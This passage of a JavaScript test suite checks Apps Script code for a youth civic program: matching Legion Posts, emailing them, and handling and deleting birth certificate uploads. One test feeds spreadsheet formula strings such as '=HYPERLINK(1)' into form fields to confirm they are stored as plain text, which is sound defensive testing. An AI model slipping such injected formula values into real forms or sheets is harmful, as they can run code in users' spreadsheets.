	assert.match(g.applyAssignments_([{ applicant_id: id(1), sponsorship_id: sid(1) }], ...index())[0].reason, /already covered/);
	assert.match(g.applyAssignments_([{ applicant_id: id(5), sponsorship_id: sid(1) }], ...index())[0].reason, /Post may still pay/);
});

// ---------------------------------------------------------------------------
// Posts: the tracker, suggestions, and emails
// ---------------------------------------------------------------------------

const TRACKER_ADDRESS = "https://docs.google.com/spreadsheets/d/test-tracker-id/edit?gid=1#gid=1";
const TRACKER_POSTS = [
	["Boise Post 2", "Boise", "Ada", "Pat Commander", "Lee Helper (Adjutant)", "Cmdr 208-555-0101", "two@example.com; adj2@example.com; TWO@example.com (Post)", "Yes"],
	["Boise Post 136", "Boise", "Ada", "", "", "", "p136@example.com", "Yes"],
	["Meridian Post 113", "Meridian", "Ada", "", "", "", "p113@example.com", "Yes"],
	["Twin Falls Post 7", "Twin Falls", "Twin Falls", "", "", "", "seven@example.com", "Yes"],
	["Clark Fork Post 146", "Clark Fork", "Bonner", "", "", "", "", "Yes"],
	["Sandpoint Post 15", "Sandpoint", "Bonner", "", "", "", "p15@example.com", "Yes"],
	["Weiser Post 42", "Weiser", "Washington", "", "", "", "p42@example.com", "No"],
	["Rigby Post 20", "Rigby", "Jefferson", "", "", "", "p20@example.com", "Yes"],
];
const TRACKER_SCHOOLS = [
	["Boise High School", "Boise", "Ada", "Boise Post 136 (~4 mi); also Boise Post 2 (same distance)"],
	["Meridian High School", "Meridian", "Ada", "Meridian Post 113 (in town)"],
	["Clark Fork Jr/Sr High School", "Clark Fork", "Bonner", "Clark Fork Post 146 (in town). No contacts on file for it; nearest Post with contacts: Sandpoint Post 15 (~20 mi)"],
	["Timberline High School (Boise)", "Boise", "Ada", "Boise Post 2 (~3 mi)"],
	["Timberline High School (Weippe)", "Weippe", "Clearwater", "Twin Falls Post 7 (~99 mi)"],
];

/** Eight approved students who asked for help, with the tracker connected. */
function postSheet() {
	const ctx = freshScript();
	const { g, services, config } = ctx;
	g.setup();
	const tab = (name, rows) => {
		const sheet = services.tracker.insertSheet(name);
		rows.forEach((row, r) => row.forEach((value, c) => sheet.set(r + 1, c + 1, value)));
	};
	tab("Legion Posts", [["Post", "Town", "County", "Commander", "Other contact", "Phone", "Email", "Use for referrals"], ...TRACKER_POSTS]);
	tab("Schools", [["School", "City", "County", "Nearest Legion post (straight-line distance)"], ...TRACKER_SCHOOLS]);
	const add = (extra) => { const saved = post(g, goodApplication(config, { preferred_post: "", ...extra, email: `s${submissions}@example.com`, parent_email: `parent${submissions}@example.com` })); assert.equal(saved.ok, true, JSON.stringify(saved)); };
	add({ first_name: "Tie", high_school: "Boise High" });
	add({ first_name: "Near", high_school: "Meridian HS" });
	add({ first_name: "Noemail", high_school: "Clark Fork High School", city: "Clark Fork", county: "Bonner" });
	add({ first_name: "Twin", high_school: "Timberline High School", city: "Boise", county: "Ada" });
	add({ first_name: "Named", high_school: "Meridian HS", preferred_post: "Post 7, Twin Falls" });
	add({ first_name: "County", high_school: "Homeschool", city: "Ririe", county: "Jefferson" });
	add({ first_name: "Closed", high_school: "Weiser High", city: "Weiser", county: "Washington", preferred_post: "42" });
	add({ first_name: "Self", high_school: "Meridian HS", payment_choice: "self" });
	const apps = services.ss.getSheetByName("Applications");
	const map = g.columnMap_(apps);
	for (let row = 2; row <= 9; row++) { apps.set(row, map.status, "Approved"); apps.set(row, map.approval_email, new Date()); }
	const byName = () => Object.fromEntries(applications(g).map((a) => [a.first_name, a]));
	services.sent.length = 0;
	services.reply = TRACKER_ADDRESS;
	return { ...ctx, apps, map, byName };
}

test("Posts and schools are copied from the tracker, keeping staff notes and never writing to it", () => {
	const { g, services } = postSheet();
	const before = JSON.stringify(services.tracker.sheets.map((s) => [...s.cells]));
	g.updatePostsFromTracker();
	assert.match(services.alerts.at(-1), /8 Posts \(8 new\) and 5 schools copied[^]*7 Posts take referrals\. 1 of those have no email address: Post 146/);
	assert.equal(services.properties.get("TRACKER_ID"), "test-tracker-id");
	const posts = services.ss.getSheetByName("Posts");
	const map = g.columnMap_(posts);
	assert.equal(posts.get(2, map.contact_name), "Pat Commander (Commander); Lee Helper (Adjutant)");
	posts.set(2, map.notes, "Call after 5");
	posts.set(10, map.post_number, 999);
	posts.set(10, map.town, "Handmade");
	services.tracker.getSheetByName("Legion Posts").set(2, 7, "new@example.com");
	services.tracker.getSheetByName("Legion Posts").appendRow(["Kuna Post 142", "Kuna", "Ada", "", "", "", "k@example.com", "Yes"]);
	services.tracker.getSheetByName("Schools").deleteRow(6);
	services.reply = "";
	g.updatePostsFromTracker(); // the address isn't asked for again
	assert.match(services.alerts.at(-1), /9 Posts \(1 new\) and 4 schools[^]*left alone: Post 999/);
	assert.equal(posts.get(2, map.email), "new@example.com");
	assert.equal(posts.get(2, map.notes), "Call after 5");
	assert.equal(posts.get(10, map.town), "Handmade");
	assert.equal(posts.get(11, map.post_number), "142");
	assert.equal(rowsOf(g, "Schools").length, 4);
	assert.doesNotMatch(JSON.stringify(services.tracker.sheets.map((s) => [...s.cells])) + before, /Lee"|GBS\d/);
});

test("a tracker that's missing, unshared, or changed leaves the Posts tab as it was", () => {
	const { g, services } = postSheet();
	services.reply = "CANCEL";
	g.updatePostsFromTracker();
	services.reply = "https://docs.google.com/spreadsheets/d/someone-elses/edit";
	g.updatePostsFromTracker();
	assert.match(services.alerts.at(-1), /didn't open/);
	assert.equal(services.properties.has("TRACKER_ID"), false);
	services.reply = TRACKER_ADDRESS;
	services.tracker.getSheetByName("Legion Posts").set(1, 7, "Contact");
	g.updatePostsFromTracker();
	assert.match(services.alerts.at(-1), /Nothing was changed\.\n\n.*no "email" column/);
	assert.equal(rowsOf(g, "Posts").length, 0);
});

test("each approved student gets the right Post, or a note saying why staff should choose", () => {
	const { g, services, apps, map, byName } = postSheet();
	g.suggestPosts();
	assert.match(services.alerts.at(-1), /Posts tab is empty/);
	g.updatePostsFromTracker();
	apps.set(3, map.status, "New");
	g.suggestPosts();
	assert.equal(byName().Near.assigned_post, "", "only approved students");
	apps.set(3, map.status, "Approved");
	g.suggestPosts();
	const got = byName();
	const note = (row) => apps.getRange(row, map.assigned_post).getNote();
	assert.deepEqual(Object.values(got).map((a) => a.assigned_post), ["", "113", "", "2", "7", "20", "", ""]);
	assert.match(note(2), /equally near Boise High School: Post 136 \(Boise\); Post 2 \(Boise\)/);
	assert.match(note(4), /no email address\. Choices: Post 146 \(Clark Fork\), no email; Post 15 \(Sandpoint\)/);
	assert.match(note(7), /only Post in Jefferson County/);
	assert.match(note(8), /No Posts are listed for Washington County/, "a Post that doesn't take referrals is never suggested");
	assert.equal(note(9), "", "families paying the fee don't need a Post");
	apps.set(3, map.assigned_post, "136");
	g.suggestPosts();
	assert.equal(byName().Near.assigned_post, "136", "a Post staff chose is never changed");
});

test("each Post is emailed once about its students, with contact details only", () => {
	const { g, services, config, apps, map, byName } = postSheet();
	g.updatePostsFromTracker();
	g.suggestPosts();
	apps.set(2, map.assigned_post, "2");
	services.answer = "NO";
	g.emailPostsAboutStudents();
	assert.equal(services.sent.length, 0, "nothing goes out without a yes");
	services.answer = "YES";
	g.emailPostsAboutStudents();
	assert.match(services.alerts.at(-2), /Email these 4 Posts\?[^]*Noemail Lee: no Assigned Post yet/);
	assert.equal(services.sent.length, 4);
	const boise = services.sent.find((m) => m.to.startsWith("two@"));
	assert.equal(boise.to, "two@example.com,adj2@example.com", "every address on file, once each");
	assert.equal(boise.replyTo, config.program_email);
	assert.match(boise.body, /Tie Lee[^]*Twin Lee[^]*Jordan Lee[^]*parent\d+@example\.com/);
	assert.match(boise.body, /payable to: American Legion Gem Boys State Inc[^]*901 W Warren/);
	assert.doesNotMatch(boise.body, /Near Lee|Named Lee/, "a Post only hears about its own students");
	const allowed = ["first_name", "last_name", "applicant_id", "high_school", "phone", "email", "parent_name", "parent_phone", "parent_email"];
	assert.deepEqual([...new Set(g.studentForPost_.toString().match(/a\.(\w+)/g).map((m) => m.slice(2)))].filter((key) => !allowed.includes(key)), []);
	services.sent.forEach((m) => assert.doesNotMatch(m.body + m.subject, /\{\w+\}|word\d|2009|birth|undefined/i));
	assert.equal(byName().Tie.status, "Sent to Post");
	assert.ok(isDate(byName().Tie.post_emailed));
	assert.equal(byName().Self.status, "Approved");
	g.emailPostsAboutStudents();
	assert.equal(services.sent.length, 4, "nobody is sent twice");
});

test("a student isn't sent to a Post without consent, an approval email, or a Post that can be emailed", () => {
	const { g, services, apps, map, byName } = postSheet();
	g.updatePostsFromTracker();
	for (let row = 2; row <= 8; row++) apps.set(row, map.assigned_post, "7");
	apps.set(2, map.parent_post_ok, "");
	apps.set(3, map.approval_email, "");
	apps.set(4, map.assigned_post, "146");
	apps.set(5, map.assigned_post, "42");
	apps.set(6, map.assigned_post, "500");
	apps.set(7, map.fee, "Needs sponsor");
	services.mail.broken = true;
	g.emailPostsAboutStudents();
	const asked = services.alerts.at(-2);
	for (const why of [/Tie Lee: their parent hasn't agreed/, /Near Lee: email the family first/, /Noemail Lee: .*no email address/, /Twin Lee: .*doesn't take referrals/, /Named Lee: Post 500 isn't on/]) assert.match(asked, why);
	assert.doesNotMatch(asked, /County Lee/, "already looking for a sponsor");
	assert.match(services.alerts.at(-1), /0 Posts emailed[^]*Post 7/);
	assert.equal(byName().Closed.status, "Approved", "a failed email changes nothing");
	services.mail.broken = false;
	services.mail.quota = 0;
	g.emailPostsAboutStudents();
	assert.match(services.alerts.at(-1), /daily email limit/);
	assert.equal(services.sent.length, 0);
});

// ---------------------------------------------------------------------------
// Birth certificates (BirthCertificates.gs)
// ---------------------------------------------------------------------------

const FORM_LINK = "https://forms.gle/test-link";
const BC_COLUMNS = ["id", "student", "dob", "result", "received", "file", "initials", "decision", "checked", "deleted", "note"];

/** Three applicants (two approved), with the birth certificate check set up. */
function certificateSheet() {
	const ctx = approvedSheet();
	const { g, services, config } = ctx;
	services.properties.set("BC_FORM_ID", services.form.id);
	services.properties.set("BC_FORM_LINK", FORM_LINK);
	g.bcSetup();
	const tab = services.ss.getSheetByName("Birth Certificates");
	const id = (n) => `${config.application.id_prefix}000${n}`;
	const row = (n) => Object.fromEntries(BC_COLUMNS.map((name, i) => [name, tab.get(n, i + 1)]));
	const set = (n, name, value) => tab.set(n, BC_COLUMNS.indexOf(name) + 1, value);
	let count = 0;
	const upload = (applicantId, lastName) => {
		const file = `file-${++count}`;
		services.drive.files.set(file, "blank.png");
		services.form.responses.add(`response-${count}`);
		const answers = [["Applicant ID", applicantId], ["Student's last name", lastName], ["Birth certificate", [file]]];
		g.bcOnForm({ response: { getId: () => `response-${count}`, getItemResponses: () => answers.map(([title, value]) => ({ getItem: () => ({ getTitle: () => title }), getResponse: () => value })) } });
		return file;
	};
	const decide = (n, value) => {
		set(n, "decision", value);
		g.bcOnEdit({ range: tab.getRange(n, BC_COLUMNS.indexOf("decision") + 1) });
	};
	const daysAgo = (n) => vm.runInContext(`new Date(Date.now() - ${n} * 864e5)`, g);
	return { ...ctx, tab, id, row, set, upload, decide, daysAgo, rows: () => tab.getLastRow() - 1 };
}

test("the two script files never share a name", () => {
	const names = (file) => [...fs.readFileSync(new URL(`../apps-script/${file}`, import.meta.url), "utf8")
		.matchAll(/^(?:function|const|let|var) (\w+)|^const .*, (\w+) =/gm)].flatMap((m) => [m[1], m[2]]).filter(Boolean);
	const code = names("Code.gs");
	const certificates = names("BirthCertificates.gs");
	assert.ok(code.length > 50 && certificates.length > 15);
	assert.deepEqual(certificates.filter((name) => code.includes(name)), []);
	assert.deepEqual(certificates.filter((name) => !/^(bc|BC)/.test(name)), []);
});

test("bcSetup lists approved students, and running it again adds nothing and keeps other triggers", () => {
	const { g, services, row, rows, id } = certificateSheet();
	assert.equal(rows(), 3);
	assert.deepEqual([row(2).id, row(2).student, row(2).dob, row(2).result], [id(1), "Help Lee", "2009-04-15", "Not received"]);
	services.triggers.push({ getHandlerFunction: () => "somethingElse" });
	g.bcSetup();
	assert.equal(rows(), 3);
	assert.deepEqual(services.triggers.map((t) => t.getHandlerFunction()).sort(), ["bcDaily", "bcOnEdit", "bcOnForm", "somethingElse"]);
});

test("bcSetup stops with a clear message if something is missing", () => {
	const { g, services } = approvedSheet();
	assert.throws(() => g.bcSetup(), /BC_FORM_ID/);
	services.properties.set("BC_FORM_ID", `https://docs.google.com/forms/d/${services.form.id}/edit`);
	assert.throws(() => g.bcSetup(), /BC_FORM_LINK/);
	services.properties.set("BC_FORM_LINK", FORM_LINK);
	services.form.titles = ["Applicant ID", "Birth certificate"];
	assert.throws(() => g.bcSetup(), /no question with "last name"/);
	assert.equal(services.triggers.length, 0);
	services.form.titles.push("Student's last name");
	g.bcSetup();
	assert.equal(services.triggers.length, 3, "the form's whole edit address works as its ID");
	g.Drive = undefined;
	assert.throws(() => g.bcSetup(), /Drive API/);
});

test("setting up or repairing the Sheet leaves the Birth Certificates tab alone", () => {
	const { g, services, tab, upload, id, set } = certificateSheet();
	upload(id(1), "Lee");
	set(3, "note", "A note");
	const before = JSON.stringify([...tab.cells]);
	g.setup();
	g.setup();
	assert.equal(services.ss.getSheetByName("Birth Certificates"), tab);
	assert.equal(JSON.stringify([...tab.cells]), before);
	assert.equal(services.ss.getSheets().at(-1), tab);
	assert.deepEqual(tab.validations.get(8).list, ["Good", "Needs new copy"]);
	assert.match(services.ss.getSheetByName("Dashboard").get(11, 2), /Birth Certificates'!D2:D"\),"Verified"/);
});

test("a good upload is checked, then deleted for good, and only the result is kept", () => {
	const { services, row, set, upload, decide, id, rows } = certificateSheet();
	const file = upload(id(1).toLowerCase(), " lee ");
	assert.equal(rows(), 3, "it uses the student's own row");
	assert.equal(row(2).result, "Ready to check");
	assert.ok(row(2).file.includes(file));
	assert.equal(services.form.responses.size, 0, "the form response is cleared");
	set(2, "initials", "DF");
	decide(2, "Good");
	assert.equal(row(2).result, "Verified");
	assert.equal(row(2).file, "");
	assert.ok(isDate(row(2).deleted));
	assert.equal(services.drive.files.size + services.drive.trash.size, 0);
	assert.equal(services.sent.length, 0, "SEND_EMAILS is off");
});

test("a wrong last name or ID goes on its own row, and can't be marked Good", () => {
	const { services, row, set, upload, decide, id, rows } = certificateSheet();
	upload(id(1), "Smith");
	upload("=HYPERLINK(1)", "=1+1");
	assert.equal(rows(), 5);
	assert.equal(row(2).result, "Not received", "the real student's row is untouched");
	assert.deepEqual([row(5).id, row(5).student, row(5).result], [`NO MATCH: ${id(1)}`, "Smith", "ID and name don't match"]);
	assert.equal(row(6).student, "'=1+1", "typed text can't run as a formula");
	set(5, "initials", "DF");
	decide(5, "Good");
	assert.equal(row(5).decision, "");
	assert.equal(services.drive.files.size, 2);
	decide(5, "Needs new copy");
	assert.equal(services.drive.files.size, 1);
});

test("names with no English letters are never treated as a match", () => {
	const { apps, map, row, upload, id } = certificateSheet();
	apps.set(2, map.last_name, "李");
	upload(id(1), "王");
	assert.equal(row(2).result, "Not received");
	assert.equal(row(5).result, "ID and name don't match");
});

test("a decision needs initials and a file, and a new upload needs new initials", () => {
	const { services, row, set, upload, decide, id } = certificateSheet();
	set(2, "initials", "DF");
	decide(2, "Good");
	assert.match(services.ss.toasts.at(-1), /no file waiting/);
	set(2, "initials", "");
	upload(id(1), "Lee");
	decide(2, "Good");
	assert.match(services.ss.toasts.at(-1), /initials/);
	assert.deepEqual([row(2).decision, row(2).result, services.drive.files.size], ["", "Ready to check", 1]);
	set(2, "initials", "DF");
	decide(2, "Needs new copy");
	assert.equal(row(2).result, "Needs new copy");
	upload(id(1), "Lee");
	assert.deepEqual([row(2).result, row(2).initials, row(2).decision], ["Ready to check", "", ""]);
});

test("a second upload replaces one that's waiting, and is thrown away after Verified", () => {
	const { services, row, set, upload, decide, id } = certificateSheet();
	upload(id(1), "Lee");
	const second = upload(id(1), "Lee");
	assert.deepEqual([...services.drive.files.keys()], [second]);
	set(2, "initials", "DF");
	decide(2, "Good");
	upload(id(1), "Lee");
	assert.equal(services.drive.files.size, 0);
	assert.equal(services.form.responses.size, 0);
	assert.deepEqual([row(2).result, row(2).initials, row(2).file], ["Verified", "DF", ""]);
});

test("a file that won't delete is never forgotten, even if the alert can't be sent", () => {
	const { g, services, row, set, upload, decide, id } = certificateSheet();
	const first = upload(id(1), "Lee");
	services.drive.stuck.add(first);
	set(2, "initials", "DF");
	decide(2, "Good");
	assert.deepEqual([row(2).result, row(2).decision], ["DELETE FAILED, try again", ""]);
	assert.doesNotMatch(services.sent.at(-1).body, new RegExp(`${first}|drive\\.google`), "alerts never link to the file");
	services.mail.broken = true;
	const second = upload(id(1), "Lee");
	assert.equal(row(2).result, "Ready to check");
	assert.ok(row(2).file.includes(first) && row(2).file.includes(second));
	services.drive.stuck.clear();
	g.bcDaily();
	assert.deepEqual([...services.drive.files.keys()], [second]);
	assert.ok(!row(2).file.includes(first) && row(2).file.includes(second));
	set(2, "initials", "DF");
	decide(2, "Good");
	const extra = `file-3`;
	services.drive.stuck.add(extra);
	upload(id(1), "Lee");
	assert.equal(row(2).result, "Verified");
	assert.ok(row(2).file.includes(extra));
	services.drive.stuck.clear();
	g.bcDaily();
	assert.deepEqual([row(2).result, row(2).file, services.drive.files.size], ["Verified", "", 0]);
});

test("the morning check adds new approvals, reminds, and deletes files left too long", () => {
	const { g, services, apps, map, row, rows, set, upload, id, daysAgo } = certificateSheet();
	apps.set(5, map.status, "Confirmed");
	upload(id(1), "Lee");
	upload(id(2), "Lee");
	set(2, "received", daysAgo(4));
	set(3, "received", daysAgo(15));
	g.bcDaily();
	assert.equal(rows(), 4);
	assert.equal(row(5).student, "Later Lee");
	assert.equal(row(2).result, "Ready to check");
	assert.deepEqual([row(3).result, row(3).file], ["Expired, ask again", ""]);
	assert.deepEqual([...services.drive.files.keys()], ["file-1"]);
	assert.deepEqual(services.sent.map((m) => [m.to, m.body]), [["owner@example.com", "1 birth certificate(s) have been waiting 3+ days."]]);
});

test("with SEND_EMAILS on, the parent hears the result", () => {
	const { g, services, set, upload, decide, id } = certificateSheet();
	vm.runInContext("BC.SEND_EMAILS = true", g);
	upload(id(1), "Lee");
	set(2, "initials", "DF");
	set(2, "note", "the photo is blurry");
	decide(2, "Needs new copy");
	assert.equal(services.sent[0].to, "help.parent@example.com");
	assert.match(services.sent[0].body, /the photo is blurry[^]*forms\.gle\/test-link/);
	upload(id(1), "Lee");
	set(2, "initials", "DF");
	decide(2, "Good");
	assert.match(services.sent[1].body, /permanently deleted/);
});

test("if someone moves the tab's columns, nothing is deleted", () => {
	const { services, set, tab, upload, decide, id } = certificateSheet();
	upload(id(1), "Lee");
	set(2, "initials", "DF");
	tab.set(1, 1, "Something else");
	assert.throws(() => decide(2, "Good"), /moved or renamed/);
	assert.equal(services.drive.files.size, 1);
});

test("approval emails include the private form link once it's set", () => {
	const { g, services, config, id } = certificateSheet();
	g.emailApprovedApplicants();
	assert.equal(services.sent.length, 3);
	services.sent.forEach((m, i) => {
		assert.ok(m.body.includes(FORM_LINK) && m.body.includes(id(i + 1)));
		assert.match(m.body, /permanently delete it[^]*Google account[^]*personal one[^]*another way/);
		assert.doesNotMatch(m.body, /\{\w+\}|\n{3}/);
	});
	assert.doesNotMatch(services.alerts.at(-2), /birth certificate/);
	assert.doesNotMatch(JSON.stringify(config), /forms\.gle|docs\.google\.com\/forms/, "the link isn't in the website's settings");
	const wrong = approvedSheet();
	wrong.services.properties.set("BC_FORM_LINK", "PASTE_FORM_LINK");
	wrong.g.emailApprovedApplicants();
	wrong.services.sent.forEach((m) => assert.doesNotMatch(m.body, /birth certificate|PASTE/));
});

// ---------------------------------------------------------------------------
// Small helpers
// ---------------------------------------------------------------------------

test("helper functions", () => {
	const { g } = freshScript();
	assert.equal(g.normalizeSchool_("Boise High School"), g.normalizeSchool_("boise hs"));
	assert.equal(g.normalizeSchool_("The Borah Senior High"), "borah");
	assert.notEqual(g.normalizeSchool_("Boise High"), g.normalizeSchool_("Borah High"));
	assert.equal(g.normalizeCounty_("Twin Falls County"), "twin falls");
	assert.equal(g.classifyDesignation_("Wherever it's needed most"), "Anywhere");
	assert.equal(g.classifyDesignation_("A specific high school"), "High school");
	assert.equal(g.classifyDesignation_("Boise"), null);
	assert.equal(g.escapeForSheet_("+1 208 555 0123"), "'+1 208 555 0123");
	assert.equal(g.escapeForSheet_("Hello"), "Hello");
	assert.equal(g.fillTemplate_("Hi {first_name}, {unknown}", { first_name: "Sam" }), "Hi Sam, {unknown}");
	assert.equal(g.columnLetter_(28), "AB");
	assert.equal(g.remainingCapacity_({ delegates: 3, assigned_applicants: "A-0001, A-0002" }), 1);
});

// ---------------------------------------------------------------------------
// The Zeffy on/off switch (site-details.yaml, section 14)
// ---------------------------------------------------------------------------

const ZEFFY = {
	zeffy_url: "https://www.zeffy.com/embed/donation-form/test-giving",
	zeffy_page_url: "https://www.zeffy.com/en-US/donation-form/test-giving",
	zeffy_fee_url: PAY_LINK,
};
const withZeffy = (settings) => loadSiteDetails({ change: (raw) => Object.assign(raw.online, ZEFFY, settings) });

/** The emails to a Post and to a family paying the fee, using the site's own settings. */
function zeffyEmails(live) {
	const { data, errors } = withZeffy({ zeffy_live: live });
	assert.deepEqual(errors, []);
	const { g, services, config, apps, map, byName } = postSheet();
	config.payment_url = data.forms_config.payment_url;
	config.application.emails = data.forms_config.application.emails;
	g.updatePostsFromTracker();
	apps.set(2, map.assigned_post, "2");
	apps.set(9, map.approval_email, ""); // the family paying the fee hasn't been emailed yet
	g.emailApprovedApplicants();
	g.emailPostsAboutStudents();
	const { Tie, Self } = byName();
	const find = (address) => services.sent.find((m) => m.to.split(",")[0] === address);
	return { data, id: Tie.applicant_id, selfId: Self.applicant_id, post: find("two@example.com"), self: find(Self.email), sent: services.sent };
}

test("with Zeffy off, no address or payment link gets out, even when they're all filled in", () => {
	const { data, post: toPost, self, sent } = zeffyEmails(false);
	assert.doesNotMatch(JSON.stringify([data.online, data.application, data.forms_config]), /zeffy\.com/);
	assert.equal(self, undefined, "families can't be emailed a payment link yet");
	assert.match(toPost.body, /4\. Mail a check for \$[\d,]+ per student/);
	assert.doesNotMatch(toPost.body, /online|zeffy/i);
	sent.forEach((m) => assert.doesNotMatch(m.body, /zeffy/i));
});

test("with Zeffy on, Posts can pay by check or online, and families get the payment link", () => {
	const { data, id, selfId, post: toPost, self } = zeffyEmails(true);
	assert.deepEqual([data.online.zeffy_url, data.online.zeffy_page_url, data.online.zeffy_fee_url], Object.values(ZEFFY));
	for (const wanted of [id, PAY_LINK, "TO PAY BY CHECK", data.cost.check_payable_to_text, data.registration.mailing_address[1], "Choose one ticket per student", "Zeffy contribution to $0"]) {
		assert.ok(toPost.body.includes(wanted), `the email to a Post should include: ${wanted}`);
	}
	for (const wanted of [selfId, PAY_LINK, "full name and Applicant ID", "Zeffy contribution to $0"]) {
		assert.ok(self.body.includes(wanted), `the email to a family should include: ${wanted}`);
	}
	[toPost, self].forEach((m) => assert.doesNotMatch(m.body, /\{\w+\}/));
});

test("Zeffy can't be turned on with an address missing or mixed up", () => {
	for (const key of Object.keys(ZEFFY)) {
		assert.match(withZeffy({ zeffy_live: true, [key]: "" }).errors.join("\n"), new RegExp(`zeffy_live is true, but ${key} is empty`));
		assert.deepEqual(withZeffy({ zeffy_live: false, [key]: "" }).errors, []);
	}
	assert.match(withZeffy({ zeffy_live: true, zeffy_url: ZEFFY.zeffy_page_url }).errors.join(), /zeffy_url should be the embed address/);
	assert.match(withZeffy({ zeffy_live: true, zeffy_fee_url: ZEFFY.zeffy_url }).errors.join(), /not the embed address/);
	assert.match(withZeffy({ zeffy_live: "yes" }).errors.join(), /zeffy_live must be true or false/);
});

console.log(`Apps Script tests: ${passed} passed, ${failures.length} failed.`);
if (failures.length) {
	console.log(`\n${failures.map((f) => `✗ ${f}`).join("\n\n")}`);
	process.exit(1);
}
